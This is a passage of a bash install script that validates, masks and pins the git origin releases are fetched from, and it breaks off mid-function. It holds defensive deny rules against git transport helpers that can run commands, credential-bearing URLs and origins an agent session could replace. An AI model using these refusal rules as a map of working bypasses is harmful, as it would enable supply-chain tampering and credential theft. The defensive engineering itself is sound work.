# recorded or handed to git is the URL itself.
origin_show() {
  local u head; u="$(origin_mask "$1")"
  # A query or fragment can hold a token, whatever comes before the URL it is in
  # (a space, a helper, a scheme git does not know: SR-55). Only a plain path, no
  # ':' in it before that, is shown with its '?' or '#'.
  head="${u%%[?#]*}"
  if [ "$head" != "$u" ]; then
    case "$head" in
      *:*) u="$head?***" ;;
      /*|./*|../*) ;;
      *) u="$head?***" ;;
    esac
  fi
  show_text "$u"
}

# origin_show_whole <url> — a URL origin_url_problem has passed, as --set-origin
# shows it: with the user name of an ssh or scp-like one, which can decide which
# repository is meant (user@host:path is relative to that user's home), so the
# Operator would otherwise confirm what the prompt hides (SR-56). Such a URL is
# printable ASCII, names the host, user and path that git asks as they are
# written, and holds a user name at most, never a password. Everywhere else
# origin_show prints it.
origin_show_whole() {
  case "$1" in https://*) origin_show "$1" ;; *) show_text "$1" ;; esac
}

# origin_mask <url> — the URL without its user-info, otherwise byte for byte: no
# user-info, whatever the URL's shape (SR-35) — with a scheme, behind a transport
# helper (ext::https://…), scp-like (user@host:path), without a scheme, holding a
# '/', a space or a newline in the password. An '@' may be written %40, and the
# ':' before a password %3A: git decodes an ssh URL before it looks for them
# (SR-64). Everything before the LAST '@' is masked but a leading '<scheme>://',
# so an '@' in a URL's path hides the host too: rather too much than a password.
# Two things are shown as they are: an absolute or ./ ../ path with no ':' before
# its '@', and an http(s) URL with a %40 only in its path, behind a plain
# host[:port], where nothing decodes it. Not to be printed: origin_show is.
ORIGIN_SCHEME_RE='^[A-Za-z][A-Za-z0-9+.-]*://'
origin_mask() {
  local u="$1" pre='' tail auth
  tail="${u##*@}"
  tail="${tail##*%40}"
  if [ "$tail" = "$u" ]; then printf '%s' "$u"; return 0; fi
  case "$u" in
    //*) ;;
    /*|./*|../*)
      case "${u%"$tail"}" in *:*|*%3[Aa]*) ;; *) printf '%s' "$u"; return 0 ;; esac ;;
    *@*) ;;
    [Hh][Tt][Tt][Pp]://*|[Hh][Tt][Tt][Pp][Ss]://*)
      auth="${u#*://}"
      if [[ "${auth%%[/?#]*}" =~ $ORIGIN_AUTH_RE ]]; then printf '%s' "$u"; return 0; fi ;;
  esac
  [[ ! "$u" =~ $ORIGIN_SCHEME_RE ]] || pre="${BASH_REMATCH[0]}"
  printf '%s***@%s' "$pre" "$tail"
}

# origin_url_problem <url> — why install.sh neither pins nor asks <url> (and
# return 1); nothing and 0 for one it does. It is judged byte by byte (the C
# locale). Taken, and nothing else (SR-55):
#   - https://, ssh://, git+ssh:// and ssh+git://, in lower case. git runs a
#     program git-remote-<scheme> from PATH for every scheme it does not handle
#     itself, and it compares its own names case by case;
#   - the scp-like form, [user@]host:path, the host an IPv6 address in brackets
#     too (CR-40);
#   - an absolute path.
# Refused, each with its reason:
#   - http:// and git://, which do not authenticate the server;
#   - a transport helper, recognised as git does it: letters, digits, '+', '.'
#     and '-' up to a '::' (ext::, fd::, https::). A '::' elsewhere is part of an
#     address: ssh://git@[fd00::10]/x.git, [fd00::10]:x.git (CR-40);
#   - a leading '-' (an option), a leading or trailing space, a byte outside
#     printable ASCII, a control character among them (SR-48), more than
#     ORIGIN_MAX characters;
#   - what git and install.sh could resolve differently, or an agent could
#     replace: a leading '~', a relative path, a file:// URL (git decodes it), a
#     local path in a git checkout or led through one (SR-24);
#   - what could hold a credential, which would be stored: any '@' but the one
#     after a plain user name (which https may not have either:
#     origin_drop_userinfo comes first), a query or fragment in an https URL;
#   - what is not asked as it is written, since the Operator confirms the URL as
#     it is written (R71, SR-61, R74, SR-63, R75). What becomes of each kind
#     between the pin and the request, and so what is taken:
#       before the path, in a URL: one form, ORIGIN_AUTH_RE, with no '%' in it.
#     git decodes an ssh URL as a whole BEFORE it looks for the host, and takes a
#     bracketed part after any '@' for the host; curl decodes an https URL's host
#     and skips an empty one.
#       a host, scp-like ones too: curl and the resolver ssh asks read a host of
#     numbers (010.0.0.1, 0x7f.1, 127.1, 2130706433) as an IPv4 address that is
#     written otherwise, so only four decimal numbers from 0 to 255 without
#     leading zeros are taken, at the end of an IPv6 address too. What is taken
#     names the same server however it is rewritten: upper and lower case are one
#     host, curl shortens an IPv6 address, a dot at the end of a name only keeps a
#     search domain from being added, and :443 is https without a port.
#       an https path: curl resolves '.' and '..' segments (some versions an
#     escaped '.' too) and refuses a raw space. ORIGIN_HTTPS_PATH_RE takes the
#     characters RFC 3986 has in a path, and escapes of others alone: not of a
#     letter, a digit, '-', '.', '_' or '~', which mean the same unescaped, nor of
#     '/', '\' or a control character, which a server can take for another path.
#     These are sent as written, empty segments and slashes at the end included;
#     git adds /info/refs, without a second '/' after one. No path is '/'.
#       an ssh path: git decodes it, so only ORIGIN_ESCAPES_RE's escapes are
#     taken: of a printable character that git splits nothing at ('/', ':', '@',
#     '[', ']' and '~' are such) and that is commonly escaped (a letter, a digit,
#     '-', '.' and '_' are not: an escaped one only hides a name). An scp-like
#     path is not decoded, but git drops what stands before a '~' that is its
#     second character, and a %40 in it could be the '@' after a password. ssh
#     hands either path on as it is; '.' and '..' segments, which the server
#     resolves, are refused there too: such a URL reads as another repository.
#       a local path: git opens it as it is, without the slashes it ends in, or
#     with .git after it. '.', '..' and links are then the file system's, so
#     origin_path_workspace and origin_path_shared follow them as it does.
ORIGIN_HELPER_RE='^[A-Za-z0-9+.-]*::'
ORIGIN_USER_RE='^[^]@:/?#[]*@'
ORIGIN_ANY_SCHEME_RE='^[^/:]*://'
ORIGIN_NAME='[A-Za-z0-9_][A-Za-z0-9_.+-]*'
ORIGIN_HOST='([A-Za-z0-9_][A-Za-z0-9_.-]*|\[[0-9A-Fa-f]*:[0-9A-Fa-f]*:[0-9A-Fa-f:.]*\])'
ORIGIN_AUTH_RE="^($ORIGIN_NAME@)?$ORIGIN_HOST(:([1-9][0-9]{0,4}))?\$"
ORIGIN_SCP_RE="^($ORIGIN_NAME@)?$ORIGIN_HOST:(.+)\$"
ORIGIN_SCP_PORT_RE='^\[[^]:]*:[0-9]+\]:'
ORIGIN_BYTE='(25[0-5]|2[0-4][0-9]|1[0-9][0-9]|[1-9]?[0-9])'
ORIGIN_IPV4_RE="^$ORIGIN_BYTE\\.$ORIGIN_BYTE\\.$ORIGIN_BYTE\\.$ORIGIN_BYTE\$"
ORIGIN_NUMBERS_RE='^(0[Xx][0-9A-Fa-f]*|[0-9]+)(\.+(0[Xx][0-9A-Fa-f]*|[0-9]+))*\.*$'
ORIGIN_HTTPS_CHARS_RE="^[A-Za-z0-9._~!\$&'()*+,;=:/%-]*\$"
ORIGIN_HTTPS_PATH_RE="^([A-Za-z0-9._~!\$&'()*+,;=:/-]|%(2[0-9A-Ca-c]|3[A-Fa-f]|40|5[BDEbde]|60|7[B-Db-d]|[89A-Fa-f][0-9A-Fa-f]))*\$"
ORIGIN_ESCAPES_RE='^[^%]*(%(2[0-9A-Ca-c]|3[B-Fb-f]|5[CEce]|60|7[B-Db-d])[^%]*)*$'
origin_url_problem() (
  local u="$1" rest="$1" kind=scp why='' p='' w before host=''
  LC_ALL=C
  if [ "${#u}" -gt "$ORIGIN_MAX" ]; then
    echo "a URL of more than $ORIGIN_MAX characters is not one install.sh asks"
    exit 1
  fi
  case "$u" in
    https://*|ssh://*|git+ssh://*|ssh+git://*) kind=url rest="${u#*://}" ;;
    /*) kind=path ;;
    *)
      # scp-like (host:path) when a ':' comes before the first '/'; else a path.
      case "${u%%/*}" in *:*) ;; *) kind=relative ;; esac
      ;;
  esac
  case "$u" in
    '') why="there is nothing to ask" ;;
    -*) why="a leading '-' is refused: git could read it as an option" ;;
    *[!\ -~]*) why="a control character or any other byte outside printable ASCII is refused" ;;
    ' '*|*' ') why="a leading or trailing space is refused: it hides what kind of URL this is" ;;
    '~'*) why="a leading '~' is refused: write the absolute path" ;;
    [Ff][Ii][Ll][Ee]://*) why="a file:// URL is refused: name a local origin by its absolute path" ;;
    [Hh][Tt][Tt][Pp]://*|[Gg][Ii][Tt]://*) why="http:// and git:// are refused: they do not authenticate the server, so whoever is on the way to it can answer in its place (use https:// or ssh)" ;;
  esac
  if [ -n "$why" ]; then :
  elif [[ "$u" =~ $ORIGIN_HELPER_RE ]]; then
    why="a transport helper ('<helper>::') is refused"
  elif [ "$kind" != url ] && [[ "$u" =~ $ORIGIN_ANY_SCHEME_RE ]]; then
    why="its scheme is refused: only https://, ssh://, git+ssh:// and ssh+git:// are asked, in lower case (git runs a program named after any scheme it does not handle itself)"
  elif [ "$kind" = relative ]; then
    why="a relative path is refused: name a local origin by its absolute path"
  elif [ "$kind" = path ]; then
    case "$u" in
      *:*@*|*:*%40*|*%3[Aa]*@*|*%3[Aa]*%40*) why="a ':' before an '@' is refused, also where either is written as an escape: it could be a password, which is never stored" ;;
    esac
    # The paths git opens for it: without the slashes it ends in, which git
    # strips (R65), and <path>.git where <path> is no repository.
    p="$(origin_path_plain "$u")"
    for p in "$p" "$p.git"; do
      [ -z "$why" ] || break
      if w="$(origin_path_workspace "$p")"; then
        why="it lies in, or is led through, a git checkout ($(show_text "$w")), where an agent can replace it: name an origin outside every checkout"
      elif origin_path_gitfile "$p"; then
        why="it is a file that sends git to another directory ('gitdir:'): name that repository itself"
      fi
    done
  else
    # before: what comes before the path. A user name is cut off only to look for
    # a second '@' behind it.
    if [ "$kind" = scp ]; then before="${u%%:*}"; else before="${rest%%/*}" p="${rest#"${rest%%/*}"}"; fi
    case "$u" in
      https://*) case "$rest" in *[?#]*) why="a query or a fragment is refused: it could hold a token, which is never stored" ;; esac ;;
      *) [[ ! "$rest" =~ $ORIGIN_USER_RE ]] || rest="${rest#"${BASH_REMATCH[0]}"}" ;;
    esac
    if [ -n "$why" ]; then :
    elif [[ "$before" = *%* ]]; then
      why="a '%' in the user name or the host is refused: it can stand for a character that makes it another host, or hide a password"
    elif [ "$kind" = scp ] && [[ "$u" =~ $ORIGIN_SCP_PORT_RE ]]; then
      why="a port in brackets is refused: write ssh://[user@]host:port/path"
    elif [[ "$rest" = *@* ]]; then
      why="an '@' after anything but a plain user name is refused: what comes before it could be a password, which is never stored"
      case "$u" in https://*) why="$why (write an '@' in the path as %40)" ;; esac
    elif [ "$kind" = scp ]; then
      if [[ ! "$u" =~ $ORIGIN_SCP_RE ]]; then
        why="it is neither a URL, nor user@host:path, nor an absolute path (a user name is letters, digits, '.', '_', '+' and '-', the host a plain name, or an IPv6 address in brackets; a port needs an ssh:// URL)"
      else
        host="${BASH_REMATCH[2]}" p="${BASH_REMATCH[3]}"
        case "$p" in
          [!/]'~'*) why="a '~' as the second character of the path is refused: git leaves out the first one" ;;
          *%40*) why="a %40 in the path is refused: it could stand for the '@' after a password, which is never stored" ;;
        esac
      fi
    elif [[ ! "$before" =~ $ORIGIN_AUTH_RE ]] || [ "${BASH_REMATCH[4]:-1}" -gt 65535 ]; then
      why="what comes before its path is not a plain [user@]host[:port]: a user name is letters, digits, '.', '_', '+' and '-', a host is a name of letters, digits, '.', '-' and '_', or an IPv6 address in brackets"
    else
      host="${BASH_REMATCH[2]}"
      case "$u" in
        https://*)
          if [[ "$p" = *%2[Ee]* ]]; then
            why="an escaped '.' (%2E) in the path is refused: curl may resolve it like a '.' of its own; write a '.' in a name as it is"
          elif [[ ! "$p" =~ $ORIGIN_HTTPS_CHARS_RE ]]; then
            why="a character in its path is refused that no https path holds as it is: write it as its escape, a space as %20"
          elif [[ ! "$p" =~ $ORIGIN_HTTPS_PATH_RE ]]; then
            why="an escape in its path is refused: a '%' stands before two hex digits, and never for a letter, a digit, '-', '_' or '~', which are written as they are, nor for a '/', a '\\' or a control character, which can be read as another path"
          fi
          ;;
        *)
          if [ -z "$p" ]; then why="it names no path on the host"
          elif [[ ! "$p" =~ $ORIGIN_ESCAPES_RE ]]; then
            why="an escape in its path is refused: git decodes an ssh URL before it asks it, so only a character that means nothing there may be escaped, a space (%20) for one, and never an '@', a '/', a ':', a letter, a digit or a byte that is not printable ASCII"
          fi
          ;;
      esac
    fi
    if [ -n "$why" ]; then :
    elif origin_host_rewritten "$host"; then
      why="a host of numbers is refused unless it is four decimal ones from 0 to 255, without leading zeros or a dot at the end: any other is read as an address that is not the one written"
    else
      case "/$p/" in
        */./*|*/../*) why="a '.' or '..' segment in the path is refused: it is resolved on the way, so another repository is asked than the URL reads as; write the path it leads to" ;;
      esac
    fi
  fi
  [ -n "$why" ] || exit 0
  [ -z "$u" ] || u="$(origin_show "$u")"
  echo "${u:-an empty URL} is not one install.sh asks: $why"
  exit 1
)

# origin_host_rewritten <host> — is it a host of numbers, or an IPv6 address that
# ends in some, other than an IPv4 address as everything writes it?
origin_host_rewritten() {
  local h="$1"
  case "$h" in
    \[*.*) h="${h##*:}"; h="${h%]}" ;;
    \[*) return 1 ;;
    *) [[ "$h" =~ $ORIGIN_NUMBERS_RE ]] || return 1 ;;
  esac
  [[ ! "$h" =~ $ORIGIN_IPV4_RE ]]
}

# origin_path_workspace <absolute path> — print the git checkout that <path>, a
# directory above it, or a symlink on the way to it lies in or leads through, and
# return 0; 1 when there is none. A link that cannot be followed is printed as
# its own answer: nobody can say where it leads.
origin_path_workspace() {
  local p="$1" to
  while [ -n "$p" ]; do
    to="$(link_leads_to "$p")" || { printf '%s' "$p"; return 0; }
    ! in_workspace "$to" || return 0
    p="${p%/*}"
  done
  return 1
}

# origin_path_plain <absolute path> — the path without the slashes it ends in.
origin_path_plain() {
  local p="$1"
  while [ "$p" != / ] && [ "${p%/}" != "$p" ]; do p="${p%/}"; done
  printf '%s' "$p"
}

# origin_path_gitfile <absolute path> — is it a file that names another git
# directory? git goes there, wherever it is, so what was judged is not what would
# be asked.
origin_path_gitfile() {
  local head=''
  [ -f "$1" ] || return 1
  IFS= read -r -n 7 head 2>/dev/null <"$1" || true
  [ "$head" = 'gitdir:' ]
}

# origin_path_shared <absolute path> — print a directory on the way to the local
# origin <path>, or that path itself, which group or others can write, the one
# the way comes to last, and return 0; 1 when there is none. The way is walked as
# the file system does it, and every directory it passes counts, one that a link
# leads into and another link or a '..' out of again included: who can write there
# can send it elsewhere. <path>.git is walked too, which git opens where <path> is
# no repository. Such an origin is pinned with a warning, not refused (SR-58):
# what an agent session can write is more than the mode bits say (its project, its
# temp directory), so this names the plain case and docs/security.md the rule.
origin_path_shared() {
  local p todo out c t n seen='//' found=''
  p="$(origin_path_plain "$1")"
  for todo in "$p/" "$p.git/"; do
    out='' n=0
    while [ -n "$todo" ]; do
      c="${todo%%/*}" todo="${todo#*/}"
      if [ "$c" = .. ]; then
        out="${out%/*}"
      elif [ -n "$c" ] && [ "$c" != . ]; then
        if [ -L "$out/$c" ]; then
          n=$((n + 1))
          [ "$n" -le 40 ] || break
          t="$(readlink "$out/$c")" || break
          case "$t" in /*) out='' ;; esac
          todo="$t/$todo"
        else
          out="$out/$c"
        fi
      fi
      # once each: a link starts again at /, which would then be the last
      case "$seen" in *"//$out//"*) continue ;; esac
      seen="$seen$out//"
      case "$(perms "${out:-/}" 2>/dev/null)" in *[2367][0-7]|*[0-7][2367]) found="${out:-/}" ;; esac
    done
  done
  [ -n "$found" ] || return 1
  printf '%s' "$found"
}

# origin_drop_userinfo <http(s) URL> — the URL with ALL its user-info (a user
# name, a password, a token given as either) removed: everything between the
# scheme and the last '@' of the authority (which ends at the first '/', '?' or
# '#').
origin_drop_userinfo() {
  local u="$1" scheme rest auth tail
  scheme="${u%%://*}" rest="${u#*://}"
  auth="${rest%%[/?#]*}" tail="${rest#"$auth"}"
  printf '%s://%s%s' "$scheme" "${auth##*@}" "$tail"
}

# origin_bare <url> — the URL without any user-info, http(s) or not: what a
# clone's origin and the pinned one are compared by. Not to be printed.
origin_bare() {
  local u="$1"
  if [[ "$u" =~ $ORIGIN_SCHEME_RE ]]; then origin_drop_userinfo "$u"; return; fi
  case "${u%%/*}" in
    *:*) [[ ! "$u" =~ $ORIGIN_USER_RE ]] || u="${u#"${BASH_REMATCH[0]}"}" ;;
  esac
  printf '%s' "$u"
}

# origin_user <url> — print the user name of an ssh or scp-like URL, without a
# password that follows it, and return 0; 1 for an http(s) URL, whose user-info
# names no repository, and for a path. Not to be printed.
origin_user() {
  local u="$1" auth
  case "$u" in
    /*|[Hh][Tt][Tt][Pp]://*|[Hh][Tt][Tt][Pp][Ss]://*) return 1 ;;
  esac
  if [[ "$u" =~ $ORIGIN_SCHEME_RE ]]; then
    u="${u#"${BASH_REMATCH[0]}"}" auth="${u%%/*}"
  else
    auth="${u%%/*}"
    case "$auth" in *:*) ;; *) return 1 ;; esac
  fi
  case "$auth" in *@*) auth="${auth%@*}"; printf '%s' "${auth%%:*}" ;; esac
}

# origin_user_note <url> <url> — said after two URLs that are printed alike: they
# differ in what origin_show does not print.
origin_user_note() {
  [ "$1" = "$2" ] || [ "$(origin_show "$1")" != "$(origin_show "$2")" ] \
    || printf ' (they differ in the user name, which is not printed)'
}

# origin_pin_read — read the pinned origin into ORIGIN_URL. 1 when the store has
# no pin; 2 when it is not one --set-origin wrote, ORIGIN_PIN_WHY saying why. The
# file is judged like any input: a regular file of yours that no other user can
# write, holding exactly one line, a URL origin_url_problem has no objection to
# (its byte count shows what `read` drops: a NUL, a second line).
ORIGIN_URL='' ORIGIN_PIN_WHY=''
origin_pin_read() {
  local f="$STORE/$ORIGIN_PIN" u='' n
  ORIGIN_URL='' ORIGIN_PIN_WHY=''
  [ -e "$f" ] || [ -L "$f" ] || return 1
  if [ -L "$f" ] || [ ! -f "$f" ]; then ORIGIN_PIN_WHY="is not a regular file"; return 2; fi
  if [ "$(owner_of "$f")" != "$(id -u)" ]; then ORIGIN_PIN_WHY="is not owned by you"; return 2; fi
  case "$(perms "$f")" in
    ''|*[2367][0-7]|*[0-7][2367]) ORIGIN_PIN_WHY="is writable by group or others"; return 2 ;;
  esac
  n="$(wc -c 2>/dev/null <"$f" | tr -d ' ')" || n=''
  if [ -z "$n" ]; then ORIGIN_PIN_WHY="cannot be read"; return 2; fi
  if [ "$n" -gt "$((ORIGIN_MAX + 1))" ]; then ORIGIN_PIN_WHY="holds more than one URL"; return 2; fi
  IFS= read -r u 2>/dev/null <"$f" || true
  if ! ORIGIN_PIN_WHY="$(origin_url_problem "$u")"; then ORIGIN_PIN_WHY="holds no usable URL: $ORIGIN_PIN_WHY"; return 2; fi
  if [ "$n" -ne "$((${#u} + 1))" ]; then ORIGIN_PIN_WHY="does not hold exactly one line"; return 2; fi
  ORIGIN_URL="$u"
}

# release_origin_url — set ORIGIN_URL, the one origin this run asks and the one a
# manifest records, from the pin the Operator confirmed (--set-origin): never
# from a clone's config, which every agent session can write (SR-3). Without a
# usable pin the run is refused, by name, before it creates anything in the
# store; there is no fallback.
release_origin_url() {
  local rc=0
  origin_pin_read || rc=$?
  case "$rc" in
    0) return 0 ;;
    1) bad "no origin is pinned in the release store $STORE, so no release can be asked for: the URL a clone names is not taken instead. Pin it first: $SELF_CMD --set-origin <url>" ;;
    *) bad "the pinned origin $STORE/$ORIGIN_PIN $ORIGIN_PIN_WHY — refused, and nothing is taken instead. Pin it again: $SELF_CMD --set-origin <url>" ;;
  esac
  return 1
}

# clone_origin_other <url> — print the origin this clone names, as it may be
# shown, and return 0 when it is another than <url>; 1 when it is the same, or
# there is none to compare (a release's own copy has no clone); 2, printing why,
# when the clone's config could not be read, 3 when that is because git gave no
# answer in time. User-info is left out of the comparison, but for the user name
# of an ssh or scp-like URL: it can name another repository (SR-56), so that it
# differs is said, without the name.
clone_origin_other() {
  local u rc=0 mine theirs note=''
  ! runs_from_release || return 1
  { u="$(rel_git config --get remote.origin.url)" || rc=$?; } 2>/dev/null
  case "$rc" in
    0) [ -n "$u" ] || return 1 ;;
    1) return 1 ;;
    142) clone_stuck_why; return 3 ;;
    127) printf 'perl, which limits how long that may take, or git is not on PATH'; return 2 ;;
    *) printf "git config exited %s on this clone's config" "$rc"; return 2 ;;
  esac
  # Not even a part of it is shown: a cut could take the '@' off a password.
  if [ "${#u}" -gt "$ORIGIN_MAX" ]; then printf 'a URL of more than %s characters' "$ORIGIN_MAX"; return 0; fi
  if theirs="$(origin_user "$u")" && mine="$(origin_user "$1")" && [ "$theirs" != "$mine" ]; then
    note=", with another user name, which is not printed"
  fi
  [ -n "$note" ] || [ "$(origin_bare "$u")" != "$(origin_bare "$1")" ] || return 1
  origin_show "$u"
  printf '%s' "$note"
}

# clone_origin_warn — the one thing the clone's own origin is good for. Not said
# by --check, whose answer is the same from every clone.
clone_origin_warn() {
  local other rc=0
  other="$(clone_origin_other "$ORIGIN_URL")" || rc=$?
  case "$rc" in
    0) warn "this clone names another origin ($other) than the one pinned in the release store ($(origin_show "$ORIGIN_URL")) — the pinned one is asked. If the releases have moved, pin the new origin: $SELF_CMD --set-origin <url>" ;;
    1) ;;
    *)
      [ "$rc" -ne 3 ] || CLONE_STUCK=1
      warn "the origin this clone names was not compared with the pinned one, which is asked: $other"
      ;;
  esac
}

# origin_pin_write <url> — replace the pin with one rename(2); the lock is held.
origin_pin_write() {
  local tmp="$STORE/.$ORIGIN_PIN.new"
  if ! rm -f "$tmp" || ! printf '%s\n' "$1" >"$tmp" || ! chmod 444 "$tmp" \
     || ! atomic_rename "$tmp" "$STORE/$ORIGIN_PIN"; then
    rm -f "$tmp"
    bad "could not write $STORE/$ORIGIN_PIN — the pin is unchanged"
    return 1
  fi
}

# --set-origin <url>: pin the origin every release is asked from, the only way to
# set or change it. It shows the pin, the new URL and, where it differs, the one
# this clone names (a typing mistake shows there), and asks for "yes" on a
# terminal. The confirmation, like the permissions.ask rules for this mode, is a
# prompt and no boundary: a program can hold a terminal too. What keeps an agent
# session out is that its sandbox cannot write the store. Nothing is created
# before the answer; an unusable pin is replaced like any other.
# DEFERRED: AB#1134 (CR-44, CR-48, CR-49, R66, R67, R70, R73)
set_origin() {
  local new="$SET_ORIGIN_URL" old='' was=none rc=0 why other ans='' shared
  # An http(s) URL's user-info goes before anything is judged, shown or stored.
  case "$new" in
    [Hh][Tt][Tt][Pp]://*|[Hh][Tt][Tt][Pp][Ss]://*)
      [ "${#new}" -gt "$ORIGIN_MAX" ] || new="$(origin_drop_userinfo "$new")" ;;
  esac
  if ! why="$(origin_url_problem "$new")"; then
    bad "$why"
    return 0
  fi
  origin_pin_read || rc=$?
  case "$rc" in
    0) old="$ORIGIN_URL" was="$(origin_show_whole "$old")" ;;
    1) ;;
    *) was="unusable, it $ORIGIN_PIN_WHY" ;;
  esac
  say "== The origin of every release on this machine =="
  say "  pinned now: $was"
  say "  to be pinned: $(origin_show_whole "$new")"
  rc=0
  other="$(clone_origin_other "$new")" || rc=$?
  case "$rc" in
    0) say "  this clone names another: $other" ;;
    1) ;;
    *) warn "the origin this clone names was not compared with it: $other" ;;
  esac
  case "$new" in
    /*)
      ! shared="$(origin_path_shared "$new")" \
        || warn "$(show_text "$shared"), on the way to that origin, is writable by group or others: whoever can write there, an agent session included, may put another repository in its place — keep a local origin outside everything a session can write"
      ;;
  esac
  if ! do_apply; then
    act "ask for \"yes\" on the terminal, then write $STORE/$ORIGIN_PIN"
    return 0
  fi
  if [ ! -t 0 ]; then
    bad "an origin is pinned only when the Operator types \"yes\" on a terminal, and stdin is none — the pin is unchanged"
    return 0
  fi
  printf 'Type "yes" to take every release from it: '
  IFS= read -r ans || ans=''
  if [ "$ans" != yes ]; then
    bad "not confirmed: the answer was not \"yes\" — the pin is unchanged"
    return 0
  fi
  store_prepare && store_lock || return 0
  store_sweep
  [ "$fail" -eq 0 ] || return 0
  origin_pin_read || true
  if [ "$ORIGIN_URL" != "$old" ]; then
    bad "another run changed $STORE/$ORIGIN_PIN while this one asked — it is left as that run wrote it; re-run"
    return 0
  fi
  origin_pin_write "$new" || return 0
  ok "origin pinned: $(origin_show_whole "$new") ($STORE/$ORIGIN_PIN)"
  if [ "$new" != "$old" ] && [ -L "$STORE/current" ]; then
    say "  a release recorded under another origin is refused by --check, a repair and a rollback until it is rolled out again: $SELF_CMD --release <tag>"
  fi
}

# origin_ask <url> <tag> <full|tip> — ask origin for release <tag> and fetch it
# into the fresh repository. Sets ORIGIN_TAG_COMMIT (the commit origin's tag
# names, peeled), ORIGIN_HEAD and ORIGIN_HEAD_NAME (its default branch; `full`
# only). `full` fetches the tag and the default branch with their history (a
# rollout judges reachability); `tip` fetches the tag's commit alone (rollback,
# repair and --check anchor a stored release to it). Returns 0; 3 when origin
# has no such tag; 1 when origin could not be asked (ORIGIN_WHY says why, with
# git's own stderr).
ORIGIN_TAG_COMMIT='' ORIGIN_HEAD='' ORIGIN_HEAD_NAME='' ORIGIN_WHY=''
origin_ask() {
  local url="$1" tag="$2" how="$3" out line sha name plain='' peeled='' hsha='' got
  local -a spec=("+refs/tags/$tag:refs/tags/$tag") shallow=()
  ORIGIN_TAG_COMMIT='' ORIGIN_HEAD='' ORIGIN_HEAD_NAME='' ORIGIN_WHY=''
  if ! fresh_repo; then
    ORIGIN_WHY="could not create a fresh repository to fetch it into${RUN_WORK_WHY:+: $RUN_WORK_WHY}"
    return 1
  fi
  if ! out="$(origin_net ls-remote --symref "$url" HEAD "refs/tags/$tag" "refs/tags/$tag^{}")"; then
    ORIGIN_WHY="git ls-remote failed: $(origin_err "$url")"
    return 1
  fi
  while IFS= read -r line; do
    sha="${line%%$'\t'*}" name="${line#*$'\t'}"
    case "$sha" in
      'ref: '*) [ "$name" != HEAD ] || ORIGIN_HEAD_NAME="${sha#ref: refs/heads/}"; continue ;;
    esac
    case "$name" in
      HEAD) hsha="$sha" ;;
      "refs/tags/$tag") plain="$sha" ;;
      "refs/tags/$tag^{}") peeled="$sha" ;;
    esac
  done < <(printf '%s\n' "$out")
  [ -n "$plain" ] || return 3
  if [ "$how" = full ]; then
    if [ -z "$hsha" ]; then
      ORIGIN_WHY="origin names no default branch"
      return 1
    fi
    spec+=("+HEAD:refs/heads/origin-default")
  else
    shallow=(--depth=1)
  fi
  if ! origin_net fetch -q --no-tags --no-write-fetch-head --no-recurse-submodules \
         ${shallow[@]+"${shallow[@]}"} "$url" "${spec[@]}" >/dev/null; then
    ORIGIN_WHY="git fetch failed: $(origin_err "$url")"
    return 1
  fi
  if ! got="$(fresh_git rev-parse -q --verify "refs/tags/$tag^{commit}" 2>/dev/null)" \
     || [ "$got" != "${peeled:-$plain}" ]; then
    ORIGIN_WHY="its tag $tag does not name a commit, or moved while it was being fetched"
    return 1
  fi
  ORIGIN_TAG_COMMIT="$got"
  if [ "$how" = full ]; then
    if ! got="$(fresh_git rev-parse -q --verify "refs/heads/origin-default^{commit}" 2>/dev/null)" \
       || [ "$got" != "$hsha" ]; then
      ORIGIN_WHY="its default branch moved while it was being fetched"
      return 1
    fi
    ORIGIN_HEAD="$got"
  fi
  return 0
}

# release_clone_problem — why this clone may not name a release (and return 1),
# or nothing and 0. No release content is read from the clone any more, but a
# clone that can substitute objects or ancestry (a replace ref, a grafts file:
# SR-2) or fetch missing objects on demand through its own configuration (a
# partial clone's promisor remote: SR-18) is refused outright: what it says a
# tag names cannot be taken at its word.
release_clone_problem() {
  local common r rc=0
  common="$(rel_git rev-parse --git-common-dir 2>/dev/null)" || rc=$?
  [ "$rc" -ne 142 ] || { echo "could not be judged: $(clone_stuck_why)"; return 1; }
  if [ "$rc" -ne 0 ] || ! common="$(cd "$REPO_DIR" && cd "$common" 2>/dev/null && pwd)"; then
    echo "is not a git repository install.sh can read"
    return 1
  fi
  if [ -e "$common/info/grafts" ] || [ -L "$common/info/grafts" ]; then
    echo "has a grafts file ($(show_text "$common/info/grafts")), which rewrites commit ancestry"
    return 1
  fi
  r="$(rel_git for-each-ref --count=1 --format='%(refname)' refs/replace/ 2>/dev/null)" || rc=$?
  [ "$rc" -ne 142 ] || { echo "could not be asked for its refs: $(clone_stuck_why)"; return 1; }
  if [ "$rc" -ne 0 ]; then
    echo "could not list its refs"
    return 1
  fi
  if [ -n "$r" ]; then
    echo "carries a replace ref ($(skills_show "$r")), which substitutes one object for another"
    return 1
  fi
  # LC_ALL=C: in a UTF-8 locale a pattern does not match a remote whose name
  # holds a byte that is no UTF-8 (SR-42). git's answer is read whole: a reader
  # that stops at the first line ends git by SIGPIPE, and pipefail then reads a
  # match as a failure (CR-31). Only exit 1 says that no such key is set; after
  # any other failure nothing is known, so the clone is refused.
  r="$(LC_ALL=C rel_git config --name-only --get-regexp '^(extensions\.partialclone|remote\..*\.promisor|remote\..*\.partialclonefilter)$' 2>/dev/null)" || rc=$?
  case "$rc" in
    0)
      # The key can hold a URL: git names an unnamed remote by it (SR-35). It is
      # cut to a length first (SR-53), and one that is longer is not shown at
      # all: the cut could take the '@' off a password.
      r="${r:0:ORIGIN_MAX + 1}"
      r="${r%%$'\n'*}"
      if [ "${#r}" -gt "$ORIGIN_MAX" ]; then r="a key of more than $ORIGIN_MAX characters"; else r="$(origin_show "$r")"; fi
      echo "is a partial clone ($r), whose missing objects git fetches on demand through the clone's own configuration"
      return 1
      ;;
    1) return 0 ;;
    142) echo "could not be asked whether it is a partial clone: $(clone_stuck_why)"; return 1 ;;
  esac
  echo "could not be asked whether it is a partial clone (git config exited $rc)"
  return 1
}

# phys_path <absolute path> — its physical path: the longest existing prefix
# resolved with `cd -P`, the rest appended as spelled (it does not exist yet).
phys_path() {
  local p="$1" rest='' base
  while [ ! -d "$p" ]; do
    base="${p##*/}"
    rest="/$base$rest"
    p="${p%/*}"
    [ -n "$p" ] || p=/
  done
  p="$(cd -P "$p" 2>/dev/null && pwd)" || return 1
  [ "$p" != / ] || p=''
  printf '%s%s' "$p" "$rest"
}

# phys_of <existing path> — where it resolves, through every symlink. A
# directory by `cd -P`; anything else by the C library's realpath via perl
# (`readlink -f` is not on every macOS, `realpath(1)` not on every Linux image).
# perl is a dependency of install.sh (README § Requirements; --check fails
# without it).
phys_of() {
  if [ -d "$1" ]; then
